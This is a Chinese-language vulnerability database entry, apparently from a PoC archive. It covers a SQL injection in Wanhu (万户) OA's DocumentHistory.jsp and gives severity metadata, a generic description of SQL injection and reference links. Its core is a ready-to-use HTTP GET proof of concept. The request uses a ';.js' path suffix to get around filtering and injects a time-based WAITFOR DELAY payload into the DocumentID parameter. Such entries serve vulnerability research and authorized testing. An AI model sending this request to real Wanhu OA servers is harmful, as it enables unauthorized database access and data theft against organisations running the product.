---
title: 万户OA DocumentHistory.jsp SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 万户
product: 万户OA
published: '2025-01-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/adf0e89e-4a6c-4362-95e6-e52846e559f8
biupoc_url: https://poc.biu.life/ti/TK3i0bq48qrEV_apJYxjD4xqgULDFSympAKEv3MHY_EaZ-KUYIgR9Hur59uqyX_JKDjcOOT8qX_ki-wZDdSujIokWdYs
references:
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://www.secevery.com/toBugInfo?id=1876575729821204481
- https://blog.csdn.net/jd_cx/article/details/148089293
- https://cn-sec.com/archives/4056793.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7%20ezOFFICE%20DocumentHistory.jsp%20SQL%E6%B3%A8%E5%85%A5.md
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
---

# 万户OA DocumentHistory.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TK3i0bq48qrEV_apJYxjD4xqgULDFSympAKEv3MHY_EaZ-KUYIgR9Hur59uqyX_JKDjcOOT8qX_ki-wZDdSujIokWdYs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：万户OA
- **收录日期**：2025-01-07
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /defaultroot/public/iSignatureHTML.jsp/DocumentHistory.jsp;.js?DocumentID=1'+WAITFOR+DELAY+'0:0:5'-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_万户oa-documenthistory-jsp-sql注入漏洞.http`](../../pocs/2025/2025_万户oa-documenthistory-jsp-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/adf0e89e-4a6c-4362-95e6-e52846e559f8
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://www.secevery.com/toBugInfo?id=1876575729821204481
- https://blog.csdn.net/jd_cx/article/details/148089293
- https://cn-sec.com/archives/4056793.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7%20ezOFFICE%20DocumentHistory.jsp%20SQL%E6%B3%A8%E5%85%A5.md
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
